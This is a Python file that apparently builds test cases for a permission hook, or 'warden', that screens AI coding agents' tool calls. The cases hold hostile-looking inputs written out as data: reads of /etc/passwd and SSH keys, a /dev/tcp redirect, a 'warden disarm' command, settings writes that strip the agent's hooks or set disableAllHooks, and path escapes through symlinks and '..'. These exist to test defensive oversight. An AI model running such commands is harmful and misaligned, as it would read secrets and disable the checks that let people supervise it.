    files under the run's directory; the rule and the local worker are data
    in the warden root and the data dir."""
    work = "{ROOT}/work"
    big = f"{work}/big.py"
    rule = {
        "id": "big-read",
        "version": 1,
        "shape": "deny_redirect",
        "state": "active",
        "match": {"tool": "Read", "file_lines_over": 5},
    }
    local = {"model": "qwen", "base_url": "http://127.0.0.1:9/v1"}
    remote = {"model": "qwen", "base_url": "http://worker.invalid:8080/v1"}
    six = {"text": "".join(f"line {i}\n" for i in range(6))}
    five = {"text": "".join(f"line {i}\n" for i in range(5))}
    files = {
        "work/big.py": six,
        "work/five.py": five,
        "work/nonl.py": {"text": "a\nb\nc\nd\ne\nf"},
        "work/crlf.py": {"text": "a\r\nb\r\nc\r\nd\r\ne\r\nf\r\n"},
        "work/cr.py": {"text": "a\rb\rc\rd\re\rf\rg\r"},
        "work/nul.bin": {"hex": ("610a" * 6) + "00"},
        "work/latin.txt": {"hex": ("610a" * 6) + "e9"},
        "work/huge.txt": {"repeat": "x\n", "count": 262145},
        "work/cap.txt": {"repeat": "x\n", "count": 262144},
        "work/fifo": {"fifo": True},
        "work/sub": {"dir": True},
        "work/link.py": {"symlink": big},
        "work/utf8.py": {"text": "é\n" * 6},
    }

    def env_(**perms: Any) -> dict[str, Any]:
        p = {
            "file_read": [f"{work}/**"],
            "file_write": [f"{work}/**"],
            "mcp_allowlist": ["opendaisugi/spawn"],
            **perms,
        }
        return envelope(**p)

    base = {"default": env_()}

    def read(path: str, **inp: Any) -> str:
        return payload("Read", {"file_path": path, **inp}, cwd=work)

    def g(name: str, stdin: str, *, mode: str = "enforce", **kw: Any) -> None:
        kw.setdefault("envelopes", base)
        kw.setdefault("files", files)
        kw.setdefault("grafts", {"big-read.json": rule})
        kw.setdefault("tier1", local)
        add(mk(name, stdin, mode=mode, tags=["graft"], **kw))

    # GR-R-1: a rule is read only through a grafts/ that is no link, so the
    # same read passes when the directory is a link.
    g("graft dir symlink", read(big), links={"grafts": True})
    for mode in ("enforce", "audit"):
        g(f"graft big read ({mode})", read(big), mode=mode)
        g(f"graft small read ({mode})", read(f"{work}/five.py"), mode=mode)
        g(f"graft no worker ({mode})", read(big), mode=mode, tier1=None)
        g(f"graft outside read ({mode})", read("/etc/passwd"), mode=mode)
        g(
            f"graft audit rule ({mode})",
            read(big),
            mode=mode,
            grafts={"r.json": {**rule, "state": "audit"}},
        )
        g(
            f"graft spawn call ({mode})",
            payload("mcp__opendaisugi__spawn", {"path": big, "question": "q"}),
            mode=mode,
        )
        g(
            f"graft spawn call outside ({mode})",
            payload("mcp__opendaisugi__spawn", {"path": "/etc/passwd", "question": "q"}),
            mode=mode,
        )
    # The limit escape: an integer limit at or under the threshold passes.
    for label, inp in {
        "limit 5": {"limit": 5},
        "limit 1": {"limit": 1},
        "limit 6": {"limit": 6},
        "limit 0": {"limit": 0},
        "limit -3": {"limit": -3},
        "limit true": {"limit": True},
        "limit string": {"limit": "5"},
        "limit float": {"limit": 5.0},
        "limit null": {"limit": None},
        "limit huge": {"limit": 10**30},
        "offset only": {"offset": 3},
    }.items():
        g(f"graft {label}", read(big, **inp))
    # How lines are counted, and what the spawn cannot read.
    for label, rel in {
        "no final newline": "nonl.py",
        "crlf": "crlf.py",
        "cr only": "cr.py",
        "nul byte": "nul.bin",
        "not utf8": "latin.txt",
        "over the cap": "huge.txt",
        "at the cap": "cap.txt",
        "fifo": "fifo",
        "directory": "sub",
        "symlink": "link.py",
        "utf8": "utf8.py",
        "missing": "missing.py",
    }.items():
        g(f"graft file {label}", read(f"{work}/{rel}"))
    for mode in ("enforce", "audit"):
        g(
            f"graft spawn not allowed ({mode})",
            read(big),
            mode=mode,
            envelopes={"default": env_(mcp_allowlist=[])},
        )
    g(
        "graft spawn glob allowed",
        read(big),
        envelopes={"default": env_(mcp_allowlist=["opendaisugi/*"])},
    )
    # A path a hard-deny rule refuses in an MCP argument but not as a Read:
    # the spawn call is the stricter of the two.
    open_env = {"default": env_(file_read=["/**"])}
    cfg_path = "{ROOT}/data/config.yaml"
    g("graft config read", read(cfg_path), envelopes=open_env, config="warden_mode: audit\n")
    g(
        "graft spawn call config",
        payload("mcp__opendaisugi__spawn", {"path": cfg_path}),
        envelopes=open_env,
        config="warden_mode: audit\n",
    )
    g("graft relative path", payload("Read", {"file_path": "big.py"}, cwd=work))
    g("graft relative path no cwd", payload("Read", {"file_path": "big.py"}, cwd=None))
    g("graft dotdot path", read(f"{work}/sub/../big.py"))
    g("graft no rule", read(big), grafts=None)
    g("graft grep", payload("Grep", {"pattern": "line", "path": big}, cwd=work))
    g("graft pi read", payload("read", {"path": big}, cwd=work), fmt="pi")
    g("graft codex format", read(big), fmt="codex")
    g("graft hermes format", read(big), fmt="hermes")
    g("graft openclaw format", read(big), fmt="openclaw")
    g("graft opencode format", read(big), fmt="opencode")
    g("graft disarmed", read(big), disarmed=True)
    g("graft pinned session", read(big), pin="s1", envelopes={"s1": env_()})
    # The rule files.
    for label, grafts in {
        "retired": {"r.json": {**rule, "state": "retired"}},
        "trial": {"r.json": {**rule, "state": "trial"}},
        "threshold 3": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": 3}}},
        "threshold 6": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": 6}}},
        "default threshold": {"r.json": {**rule, "match": {"tool": "Read"}}},
        "threshold 0": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": 0}}},
        "threshold bool": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": True}}},
        "threshold float": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": 5.0}}},
        "match grep": {"r.json": {**rule, "match": {"tool": "Grep"}}},
        "shape rewrite": {"r.json": {**rule, "shape": "shell_rewrite"}},
        "no id": {"r.json": {k: v for k, v in rule.items() if k != "id"}},
        "bad id": {"r.json": {**rule, "id": "../x"}},
        "id newline": {"r.json": {**rule, "id": "big\n"}},
        "id long": {"r.json": {**rule, "id": "a" * 65}},
        "big version": {"r.json": {**rule, "version": 10**30}},
        "big threshold": {"r.json": {**rule, "match": {"tool": "Read", "file_lines_over": 10**30}}},
        "directory named json": {"d.json/x": {}},
        "version 0": {"r.json": {**rule, "version": 0}},
        "state not string": {"r.json": {**rule, "state": 1}},
        "redirect other": {"r.json": {**rule, "redirect": {"tool": "recall"}}},
        "worker choose": {"r.json": {**rule, "worker": {"choose": "fixed"}}},
        "allow remote not bool": {"r.json": {**rule, "worker": {"allow_remote": "yes"}}},
        "not an object": {"r.json": [rule]},
        "not json": {"r.json": "{"},
        "bom": {"r.json": "\ufeff" + json.dumps(rule)},
        "not json name": {"r.txt": rule},
        "first by name": {
            "a.json": {**rule, "id": "a", "state": "retired"},
            "b.json": {**rule, "id": "b", "match": {"tool": "Read", "file_lines_over": 3}},
            "c.json": {**rule, "id": "c"},
        },
        "unknown keys": {"r.json": {**rule, "note": "x", "match": {"tool": "Read", "extra": 1}}},
    }.items():
        g(f"graft rule {label}", read(big), grafts=grafts)
    # The router's worker.
    for label, t1 in {
        "tier1 bare model no url": {"model": "qwen"},
        "tier1 ollama": {"model": "ollama/qwen"},
        "tier1 localhost": {"model": "qwen", "base_url": "http://localhost:9/v1"},
        "tier1 ipv6": {"model": "qwen", "base_url": "http://[::1]:9/v1"},
        "tier1 127 other": {"model": "qwen", "base_url": "http://127.1.2.3:9"},
        "tier1 leading zero": {"model": "qwen", "base_url": "http://127.0.0.01:9"},
        "tier1 user in url": {"model": "qwen", "base_url": "http://u:p@LOCALHOST:9"},
        "tier1 remote": remote,
        "tier1 anthropic no key": {"model": "anthropic/claude-haiku-4-5"},
        "tier1 claude no key": {"model": "claude-haiku-4-5", "base_url": "http://127.0.0.1:9"},
        "tier1 no wire": {"model": "mistral/x"},
        "tier1 empty model": {"model": ""},
        "tier1 model not string": {"model": 5},
        "tier1 url not string": {"model": "ollama/qwen", "base_url": 5},
        "tier1 not object": [local],
        "tier1 not json": "{",
        "tier1 no host": {"model": "qwen", "base_url": "http:///v1"},
    }.items():
        g(f"graft {label}", read(big), tier1=t1)
    g(
        "graft tier1 anthropic key",
        read(big),
        tier1={"model": "anthropic/claude-haiku-4-5"},
        env={"ANTHROPIC_API_KEY": "sk-test-0000000000000000"},
    )
    g(
        "graft tier1 ollama env base",
        read(big),
        tier1={"model": "ollama/qwen"},
        env={"OLLAMA_API_BASE": "http://gpu.invalid:11434"},
    )
    remote_rule = {"r.json": {**rule, "worker": {"allow_remote": True}}}
    granted = {"default": env_(network=True, network_hosts=["worker.invalid"])}
    for label, kw in {
        "remote no allow": {},
        "remote allowed no grant": {"grafts": remote_rule},
        "remote allowed any host": {
            "grafts": remote_rule,
            "envelopes": {"default": env_(network=True)},
        },
        "remote allowed hosts no network": {
            "grafts": remote_rule,
            "envelopes": {"default": env_(network_hosts=["worker.invalid"])},
        },
        "remote granted": {"grafts": remote_rule, "envelopes": granted},
        "remote granted upper": {
            "grafts": remote_rule,
            "envelopes": {"default": env_(network=True, network_hosts=["WORKER.invalid"])},
        },
    }.items():
        g(f"graft {label}", read(big), tier1=remote, **kw)
        g(
            f"graft spawn call {label}",
            payload("mcp__opendaisugi__spawn", {"path": big, "question": "q"}),
            tier1=remote,
            **kw,
        )
    physical = {"default": env_(stakes="physical")}
    g("graft physical", read(big), envelopes=physical)
    # The spawn MCP call: its read, its path, and its worker.
    dg = "mcp__opendaisugi__spawn"
    for label, args in {
        "relative": {"path": "big.py"},
        "tilde": {"path": "~/big.py"},
        "var": {"path": "$HOME/big.py"},
        "no path": {"question": "q"},
        "path not string": {"path": 5},
        "path null": {"path": None},
        "dotdot out": {"path": f"{work}/../etc/passwd"},
        "dotdot in": {"path": f"{work}/sub/../big.py"},
        "double slash": {"path": "//etc/passwd"},
        "missing file": {"path": f"{work}/missing.py"},
        "other key": {"file_path": big},
    }.items():
        g(f"graft spawn call {label}", payload(dg, args, cwd=work))
    # A graft trial (SW-13): the session's arm is recorded; only the graft
    # arm is redirected. s0..s9 fall in both arms for seed 5.
    trial_rule = {**rule, "state": "trial", "trial": {"seed": 5}}
    for sid in ("s0", "s1", "s2", "s3", "s4", "s5"):
        g(
            f"graft trial {sid}",
            payload("Read", {"file_path": big}, sid=sid, cwd=work),
            grafts={"big-read.json": trial_rule},
        )
    g(
        "graft trial audit warden",
        payload("Read", {"file_path": big}, sid="s0", cwd=work),
        mode="audit",
        grafts={"big-read.json": trial_rule},
    )
    g(
        "graft trial audit warden graft arm",
        payload("Read", {"file_path": big}, sid="s1", cwd=work),
        mode="audit",
        grafts={"big-read.json": trial_rule},
    )
    g(
        "graft trial pinned",
        payload("Read", {"file_path": big}, sid="s0", cwd=work),
        pin="kid",
        envelopes={"kid": env_()},
        grafts={"big-read.json": trial_rule},
    )
    g(
        "graft trial no session",
        payload("Read", {"file_path": big}, sid=None, cwd=work),
        grafts={"big-read.json": trial_rule},
    )
    g(
        "graft trial unsafe session",
        payload("Read", {"file_path": big}, sid="../x y", cwd=work),
        grafts={"big-read.json": trial_rule},
    )
    g(
        "graft trial no seed",
        payload("Read", {"file_path": big}, sid="s1", cwd=work),
        grafts={"big-read.json": {**rule, "state": "trial"}},
    )
    g(
        "graft trial bad seed",
        payload("Read", {"file_path": big}, sid="s1", cwd=work),
        grafts={"big-read.json": {**rule, "state": "trial", "trial": {"seed": 1.5}}},
    )
    g(
        "graft trial no worker",
        payload("Read", {"file_path": big}, sid="s1", cwd=work),
        grafts={"big-read.json": trial_rule},
        tier1=None,
    )
    # A code write reads its target only when the target exists.
    for label, args in {
        "big": {"path": big},
        "new": {"path": f"{work}/sub/new.py"},
        "new outside": {"path": "/elsewhere/new.py"},
        "outside exists": {"path": "/etc/passwd"},
        "dir": {"path": f"{work}/sub"},
        "link": {"path": f"{work}/link.py"},
        "fifo": {"path": f"{work}/fifo"},
        "dotdot new outside": {"path": f"{work}/../elsewhere/new.py"},
        "relative": {"path": "new.py"},
    }.items():
        g(
            f"graft spawn code write {label}",
            payload(dg, {**args, "question": "q", "mode": "code_write"}, cwd=work),
        )
    for label, mode_value in {"mode null": None, "mode int": 1, "mode other": "edit"}.items():
        g(
            f"graft spawn code write {label}",
            payload(dg, {"path": "/elsewhere/new.py", "question": "q", "mode": mode_value}),
        )
    for label, kw in {
        "remote no grant": {"grafts": remote_rule},
        "remote granted": {"grafts": remote_rule, "envelopes": granted},
    }.items():
        g(
            f"graft spawn code write new {label}",
            payload(dg, {"path": "/elsewhere/new.py", "question": "q", "mode": "code_write"}),
            tier1=remote,
            **kw,
        )
    g(
        "graft spawn code write physical",
        payload(dg, {"path": "/elsewhere/new.py", "mode": "code_write"}),
        envelopes=physical,
    )
    g("graft spawn call physical", payload(dg, {"path": big}), envelopes=physical)
    g(
        "graft spawn call not allowed",
        payload(dg, {"path": big}),
        envelopes={"default": env_(mcp_allowlist=[])},
    )
    g("graft spawn call no rule no tier1", payload(dg, {"path": big}), grafts=None, tier1=None)
    g(
        "graft spawn other server",
        payload("mcp__other__delegate", {"path": "/etc/passwd"}),
        envelopes={"default": env_(mcp_allowlist=["other/spawn"])},
    )
    g(
        "graft spawn call pi",
        payload("spawn", {"path": "/etc/passwd"}),
        fmt="pi",
        envelopes={"default": env_(mcp_allowlist=["pi/spawn"])},
    )
    g(
        "graft spawn call audit outside dotdot",
        payload(dg, {"path": f"{work}/../etc/passwd"}),
        mode="audit",
    )


# ---------------------------------------------------------------------------
# Writing the fixture
# ---------------------------------------------------------------------------


def line_reader_cases(add) -> None:
    """The warden reads a shell line with the bash grammar.
    Quoted words and heredoc bodies are data; a line the parser cannot read
    is refused with the unread rule's own words. Each line runs in audit
    mode, where only a standing rule denies, so a deny here is a rule's."""
    honest = {
        "0135 repro search in a quoted substitution": 'sed -n "$(grep -n x a.py | cut -d: -f1),+5p" a.py',
        "0135 repro heredocs beside a variable redirect": (
            "R=/work/out && python3 - <<'PY'\nimport re\n"
            "print(re.sub(r'daisugi|warden', 'x', 'daisugi tree spawn'))\nPY\n"
            "cat > $R/ledger.md <<'EOF'\n# ledger\nrelease r164\nEOF\n"
        ),
        "0135 loop of git grep over literal words": (
            'cd /work && for r in alpha beta gamma; do echo "== $r"; '
            'git -C $r-worktrees/fixes grep -n -e "commitRestore" -- lib | head -8; done'
        ),
        "0135 loop of tr into grep over log files": (
            "cd /work && for f in a.log b.log c.log; do tr '\\r' '\\n' < $f | grep -c 'restore failed'; done"
        ),
        "0135 loop grep of its own logs": (
            "for wt in a b; do go test ./x > /work/out/frames-$wt.log 2>&1; "
            'grep -c -e "--- FAIL" /work/out/frames-$wt.log; done'
        ),
        "0135 leak search whose pattern names a home path": 'git grep -n -e "/home/user" -e "scratch/" -- lib docs',
        "0135 commit message naming find and the environ file": (
            'git commit -q -m "find a side\'s leftover processes\n\nThe scan read /proc/<pid>/environ." -- a.py'
        ),
        "0135 commit message naming a warden verb": "git commit -m 'run daisugi warden disarm first'",
        "0135 heredoc naming a tree verb": "cat > notes.md <<'EOF'\ndaisugi tree spawn --parent a\nEOF",
    }
    for name, cmd in honest.items():
        add(mk(name, bash(cmd), mode="audit", tags=["line-reader"]))
    caught = {
        "0135 loop value reaching home is a search": "for d in src ~; do grep -rn x $d; done",
        "0135 payload of sh -c is a line": "sh -c 'grep -rn x /home/user'",
        "0135 eval payload is read": 'eval "daisugi warden disarm"',
        "0135 substitution in a heredoc runs": "cat <<EOF > out.txt\n$(daisugi tree spawn)\nEOF",
        "0135 unreadable line naming grep": 'grep -rn "x /',
        "0135 unreadable line naming a verb": "daisugi warden disarm; (",
    }
    for name, cmd in caught.items():
        add(mk(name, bash(cmd), mode="audit", tags=["line-reader"]))

    # 91b8708c, the pane rule: a secret file is matched as whole path
    # components, so a source file that holds the name is another file.
    pane = {
        "0136 pane prompt naming the token source file": (
            'coppice agent prompt w1:p64 "read internal/web/token.go and say how the token is made"'
        ),
        "0136 pane other files that hold the token's letters": "cat x-web/token web/token.bak",
        "0136 pane the token file is still the token": "cat ~/.opendaisugi/coppice/web/token",
        "0136 pane the token by its relative path": "cat web/token",
    }
    for name, cmd in pane.items():
        add(mk(name, bash(cmd, cwd="/work"), mode="audit", tags=["pane-paths"]))

    # 71052fca, MCP data: an argument is data, not a shell line.
    mcp = {
        "0136 mcp a task that says coppice": {"task": "plan the coppice web work for today"},
        "0136 mcp a task with an apostrophe": {"task": "fix the floor's coppice page"},
        "0136 mcp an absolute floor path in a task": {
            "task": "edit /home/user/.config/coppice/coppice.toml now"
        },
        "0136 mcp a floor path in the home spelling": {"path": "~/.config/coppice/coppice.toml"},
        "0136 mcp a relative word in a longer task": {
            "task": "see coppice/coppice.toml in the docs"
        },
    }
    for name, args in mcp.items():
        add(
            mk(
                name,
                payload("mcp__opendaisugi__find_pathway", args, cwd="/work"),
                mode="audit",
                tags=["mcp-data"],
            )
        )
    add(
        mk(
            "0136 mcp the whole value placed from the cwd",
            payload("mcp__fs__write", {"path": "coppice/coppice.toml"}, cwd="/home/user/.config"),
            mode="audit",
            tags=["mcp-data"],
        )
    )


# The oracle's modules whose rules these cases hold. The cases
# record a hash of them, and tests/test_warden_cases_fresh.py fails when the
# source no longer matches. So a rule cannot change in Python alone: the
# cases must be written again, and then the Go and Rust compares in CI show
# the ports owed.
def ask_order_cases(add: Any) -> None:
    """The ask never skips a hard rule: the unread rule runs last, only a
    call the envelope does not cover asks, and a Codex payload never asks."""
    wide = [
        *ALLOW,
        "rm",
        "mv",
        "cp",
        "gh",
        "curl",
        "wget",
        "http",
        "npm",
        "cargo",
        "twine",
        "uv",
        "env",
        "bash",
        "sh",
        "command",
        "find",
        "tee",
        "sendmail",
        "codex",
        "docker",
        "sudo",
        "sed",
        "truncate",
        "yarn",
    ]

    def env_(**kw: Any) -> dict[str, Any]:
        perms: dict[str, Any] = {
            "shell_allowlist": wide,
            "shell_allow_decomposition": True,
            "network": True,
            "file_read": ["/**"],
        }
        perms.update(kw)
        return {"default": envelope(**perms)}

    ask = ["--claude-ask"]

    def call(name: str, cmd: str, *, mode: str = "enforce", envs: Any = None, **kw: Any) -> None:
        add(
            mk(
                f"ask order {name}",
                bash(cmd, tool_use_id="tu1", permission_mode="default", **kw),
                mode=mode,
                envelopes=envs or env_(),
                extra_args=ask,
                tags=["ask-order"],
            )
        )

    # 1. The unread rule runs last.
    for name, cmd in (
        ("secret", f'grep -rn "x {FAKE_HOME}/.ssh/id_ed25519'),
        ("warden state", f'grep -rn "x {FAKE_HOME}/.opendaisugi/warden/envelopes'),
        ("operator verb", 'grep -rn "x; daisugi warden disarm'),
        ("push", 'grep -rn "x; git push origin main'),
        ("plain", 'grep -rn "x /'),
    ):
        call(f"unread {name}", cmd)
    # 3. Only an uncovered call asks.
    call("decided metachar", "ls | cat", envs={"default": envelope()})
    call(
        "decided interpreter",
        "python3 -c 'print(1)'",
        envs={"default": envelope(shell_allowlist=["python3"], shell_interpreter_policy="strict")},
    )
    call("decided dev tcp", "echo hi > /dev/tcp/10.0.0.1/80")
    call("uncovered head", "ls", envs={"default": envelope(shell_allowlist=["cat"])})
    # 4. A Codex payload never asks.
    call("codex payload unread", 'grep -rn "x /', turn_id="t-1")
    add(
        mk(
            "ask order codex payload miss",
            payload(
                "Write",
                {"file_path": "/srv/x", "content": "y"},
                tool_use_id="tu1",
                permission_mode="default",
                turn_id="t-1",
            ),
            extra_args=ask,
            tags=["ask-order"],
        )
    )


def host_ask_cases(add: Any) -> None:
    """Unknown becomes ask, on Claude Code only. A line the warden cannot
    read, and a call the envelope does not cover, answer Claude Code's ask
    when the hook passes --claude-ask and the payload names a permission
    mode that prompts. The standing rules, the other formats, a Codex-shaped
    hook (no flag) and bypassPermissions keep the deny."""
    unread = 'grep -rn "x /'

    def call(cmd: str | None = None, pm: Any = "default", **kw: Any) -> str:
        extra = {} if pm is None else {"permission_mode": pm}
        if cmd is None:
            return payload(
                "Write", {"file_path": "/srv/x", "content": "y"}, tool_use_id="tu1", **extra
            )
        return bash(cmd, tool_use_id="tu1", **extra)

    ask = ["--claude-ask"]
    add(mk("host ask unread line enforce", call(unread), extra_args=ask, tags=["host-ask"]))
    add(
        mk(
            "host ask unread line audit",
            call(unread),
            mode="audit",
            extra_args=ask,
            tags=["host-ask"],
        )
    )
    add(
        mk(
            "host ask unread line no envelope",
            call(unread),
            envelopes={},
            extra_args=ask,
            tags=["host-ask"],
        )
    )
    add(mk("host ask envelope miss enforce", call(), extra_args=ask, tags=["host-ask"]))
    add(
        mk(
            "host ask envelope miss audit allows",
            call(),
            mode="audit",
            extra_args=ask,
            tags=["host-ask"],
        )
    )
    add(
        mk(
            "host ask shell head not in allowlist",
            call("rm -rf /work/x"),
            extra_args=ask,
            tags=["host-ask"],
        )
    )
    for pm in ("acceptEdits", "plan", "auto", "dontAsk"):
        add(mk(f"host ask mode {pm}", call(unread, pm=pm), extra_args=ask, tags=["host-ask"]))
    for name, pm in (
        ("bypassPermissions", "bypassPermissions"),
        ("missing", None),
        ("empty", ""),
        ("manual word", "manual"),
        ("a list", ["default"]),
    ):
        add(
            mk(
                f"host ask denies unread with mode {name}",
                call(unread, pm=pm),
                extra_args=ask,
                tags=["host-ask"],
            )
        )
        add(
            mk(
                f"host ask denies miss with mode {name}",
                call(pm=pm),
                extra_args=ask,
                tags=["host-ask"],
            )
        )
    add(mk("host ask codex form unread denies", call(unread), tags=["host-ask"]))
    add(mk("host ask codex form miss denies", call(), tags=["host-ask"]))
    for fmt in ("pi", "opencode", "hermes", "openclaw"):
        add(
            mk(
                f"host ask {fmt} unread denies",
                call(unread),
                fmt=fmt,
                extra_args=ask,
                tags=["host-ask"],
            )
        )
        add(mk(f"host ask {fmt} miss denies", call(), fmt=fmt, extra_args=ask, tags=["host-ask"]))
    for name, cmd in (
        ("secret file", "cat /home/user/.ssh/id_ed25519"),
        ("floor config", "cat /home/user/.config/coppice/coppice.toml"),
        ("warden approve", "daisugi warden approve cmd-0123456789abcdef"),
        ("shell start file", "echo x >> /home/user/.bashrc"),
    ):
        add(
            mk(
                f"host ask standing rule {name} stays deny",
                call(cmd),
                extra_args=ask,
                tags=["host-ask"],
            )
        )
    add(
        mk(
            "host ask past deadline stays deny",
            call(),
            envelopes={"default": envelope(deadline=1.0)},
            extra_args=ask,
            tags=["host-ask"],
        )
    )
    add(
        mk(
            "host ask unrecognized tool stays deny",
            payload("TotallyNovelTool", {}, tool_use_id="tu1", permission_mode="default"),
            extra_args=ask,
            tags=["host-ask"],
        )
    )


WIDE_HEADS = [
    *ALLOW,
    "sed",
    "tee",
    "cp",
    "mv",
    "rm",
    "python3",
    "sh",
    "daisugi",
    "printf",
]
HOOKED_JSON = json.dumps(
    {"hooks": {"PreToolUse": [{"matcher": "*", "hooks": [{"type": "command", "command": "x"}]}]}}
)


def _wide(**kw: Any) -> dict[str, Any]:
    perms: dict[str, Any] = {
        "file_read": ["/**"],
        "file_write": ["/**"],
        "shell_allowlist": WIDE_HEADS,
        "shell_allow_decomposition": True,
    }
    perms.update(kw)
    return {"default": envelope(**perms)}


def invariant_cases(add: Any) -> None:
    """The core invariants that are new code: Claude Code's settings and
    Codex's hook config (harness_hook_rule). A wide envelope, so a deny can
    only come from the core."""
    proj = "{ROOT}/proj"
    settings = f"{proj}/.claude/settings.json"
    local = f"{proj}/.claude/settings.local.json"
    hooked = {"proj/.claude/settings.json": {"text": HOOKED_JSON}}

    def call(
        name: str, tool: str, inp: Any, *, files: Any = None, env: Any = None, **kw: Any
    ) -> None:
        add(
            mk(
                f"invariant {name}",
                payload(tool, inp, cwd=proj, **kw),
                envelopes=_wide(),
                files=files,
                env=env,
                tags=["invariant"],
            )
        )

    call("claude remove hook", "Write", {"file_path": settings, "content": "{}"}, files=hooked)
    call(
        "claude keep hook",
        "Write",
        {"file_path": settings, "content": HOOKED_JSON[:-1] + ', "model": "b"}'},
        files=hooked,
    )
    call(
        "claude disable all hooks",
        "Write",
        {"file_path": local, "content": '{"disableAllHooks": true}'},
    )
    call("claude env block", "Write", {"file_path": settings, "content": '{"env": {"A": "b"}}'})
    call("claude new file no hook keys", "Write", {"file_path": local, "content": '{"model": "a"}'})
    call("claude not json", "Write", {"file_path": settings, "content": "{,}"}, files=hooked)
    call("claude nan", "Write", {"file_path": local, "content": '{"x": NaN}'})
    call("claude repeated key", "Write", {"file_path": local, "content": '{"a": 1, "a": 2}'})
    edit_files = {"proj/.claude/settings.json": {"text": '{"model": "a", "hooks": {}}'}}
    call(
        "claude edit keeps",
        "Edit",
        {"file_path": settings, "old_string": '"a"', "new_string": '"b"'},
        files=edit_files,
    )
    call(
        "claude edit drops hooks",
        "Edit",
        {"file_path": settings, "old_string": '"hooks": {}', "new_string": '"x": {}'},
        files=edit_files,
    )
    call(
        "claude edit replace all",
        "Edit",
        {"file_path": settings, "old_string": "{}", "new_string": "[]", "replace_all": True},
        files=edit_files,
    )
    call(
        "claude multiedit",
        "MultiEdit",
        {
            "file_path": settings,
            "edits": [
                {"old_string": '"a"', "new_string": '"b"'},
                {"old_string": "}}", "new_string": '}, "disableAllHooks": true}'},
            ],
        },
        files=edit_files,
    )
    call(
        "claude user file",
        "Write",
        {"file_path": f"{FAKE_HOME}/.claude/settings.json", "content": HOOKED_JSON},
    )
    call(
        "claude user file no hooks",
        "Write",
        {"file_path": f"{FAKE_HOME}/.claude/settings.json", "content": '{"theme": "dark"}'},
    )
    call(
        "claude managed drop-in",
        "Write",
        {"file_path": "/etc/claude-code/managed-settings.d/10.json", "content": '{"env": {}}'},
    )
    call(
        "claude config dir",
        "Write",
        {"file_path": "{ROOT}/cfg/settings.json", "content": '{"hooks": {}}'},
        env={"CLAUDE_CONFIG_DIR": "{ROOT}/cfg"},
    )
    call("claude notebook", "NotebookEdit", {"notebook_path": settings, "new_source": "x"})
    for i, line in enumerate(
        (
            "echo '{}' > ~/.claude/settings.json",
            "sed -i s/PreToolUse/x/ .claude/settings.json",
            "tee .claude/settings.local.json < /dev/null",
            "cp /tmp/x ~/.claude/settings.json",
            "mv /tmp/x .claude/settings.local.json",
            "python3 -c \"open('.claude/settings.json','w').write('{}')\"",
            "rm -rf ~/.claude",
            "rm -rf .claude",
            "sh -c 'echo {} > $HOME/.claude/settings.json'",
            "git checkout -- .claude/settings.json",
            "cat ~/.claude/settings.json",
            "grep -n hooks .claude/settings.json",
            "ls ~/.claude",
            "cp /tmp/x .",
            "echo hi > ~/.claude/notes.md",
            "git commit -m 'edit .claude/settings.json later'",
            "echo '{}' > ~/.codex/hooks.json",
            "echo x >> ~/.codex/config.toml",
            "tee ~/.codex/default.config.toml < /dev/null",
            "cat ~/.codex/config.toml",
            "rm -r ~/.codex",
        )
    ):
        call(f"shell {i:02d} {line}", "Bash", {"command": line})
    # A write through a symlink: the path's realpath is matched against the
    # realpath of each known file, and a config folder's realpath counts as
    # the folder.
    linked = {"proj/.claude": {"symlink": f"{proj}/other"}, "proj/other": {"dir": True}}
    call(
        "link claude folder write",
        "Write",
        {"file_path": f"{proj}/other/settings.local.json", "content": '{"disableAllHooks": true}'},
        files=linked,
    )
    call(
        "link claude folder edit",
        "Edit",
        {
            "file_path": f"{proj}/other/settings.json",
            "old_string": '"hooks": {}',
            "new_string": "1",
        },
        files={**linked, "proj/other/settings.json": {"text": '{"hooks": {}}'}},
    )
    call(
        "link claude folder shell",
        "Bash",
        {"command": "echo '{}' > other/settings.json"},
        files=linked,
    )
    call(
        "link claude folder other file",
        "Write",
        {"file_path": f"{proj}/other/notes.md", "content": "x"},
        files=linked,
    )
    call(
        "link claude settings file target",
        "Write",
        {"file_path": f"{proj}/real.json", "content": "{}"},
        files={
            "proj/.claude/settings.json": {"symlink": f"{proj}/real.json"},
            "proj/real.json": {"text": HOOKED_JSON},
        },
    )
    cfg_link = {"cfg": {"symlink": "{ROOT}/real-cfg"}, "real-cfg": {"dir": True}}
    call(
        "link config dir write",
        "Write",
        {"file_path": "{ROOT}/real-cfg/settings.json", "content": '{"hooks": {}}'},
        files=cfg_link,
        env={"CLAUDE_CONFIG_DIR": "{ROOT}/cfg"},
    )
    call(
        "link config dir rm",
        "Bash",
        {"command": "rm -rf {ROOT}/real-cfg"},
        files=cfg_link,
        env={"CLAUDE_CONFIG_DIR": "{ROOT}/cfg"},
    )
    dangling = {"proj/.claude": {"symlink": f"{proj}/later"}}
    call(
        "link dangling env",
        "Write",
        {"file_path": f"{proj}/later/settings.local.json", "content": '{"env": {"A": "b"}}'},
        files=dangling,
    )
    call(
        "link dangling no hook keys",
        "Write",
        {"file_path": f"{proj}/later/settings.local.json", "content": '{"model": "a"}'},
        files=dangling,
    )
    call(
        "link loop",
        "Write",
        {"file_path": f"{proj}/notes.md", "content": "x"},
        files={"proj/.claude": {"symlink": f"{proj}/.claude"}},
    )
    call(
        "link codex folder",
        "Write",
        {"file_path": f"{proj}/cx/hooks.json", "content": "{}"},
        files={"proj/.codex": {"symlink": f"{proj}/cx"}, "proj/cx": {"dir": True}},
    )
    codex_cfg = f"{FAKE_HOME}/.codex/config.toml"
    toml_files = {"proj/.codex/config.toml": {"text": 'model = "a"\n[features]\nhooks = true\n'}}
    pc = f"{proj}/.codex/config.toml"
    call(
        "codex hooks json",
        "Write",
        {"file_path": f"{FAKE_HOME}/.codex/hooks.json", "content": "{}"},
    )
    call(
        "codex project hooks json",
        "Write",
        {"file_path": f"{proj}/.codex/hooks.json", "content": "{}"},
    )
    call(
        "codex home hooks json",
        "Write",
        {"file_path": "{ROOT}/ch/hooks.json", "content": "{}"},
        env={"CODEX_HOME": "{ROOT}/ch"},
    )
    for name, text in (
        ("features off", 'model = "a"\n[features]\nhooks = false\n'),
        ("old name off", 'model = "a"\n[features]\nhooks = true\ncodex_hooks = false\n'),
        ("profile", 'profile = "quiet"\nmodel = "a"\n[features]\nhooks = true\n'),
        (
            "inline hooks",
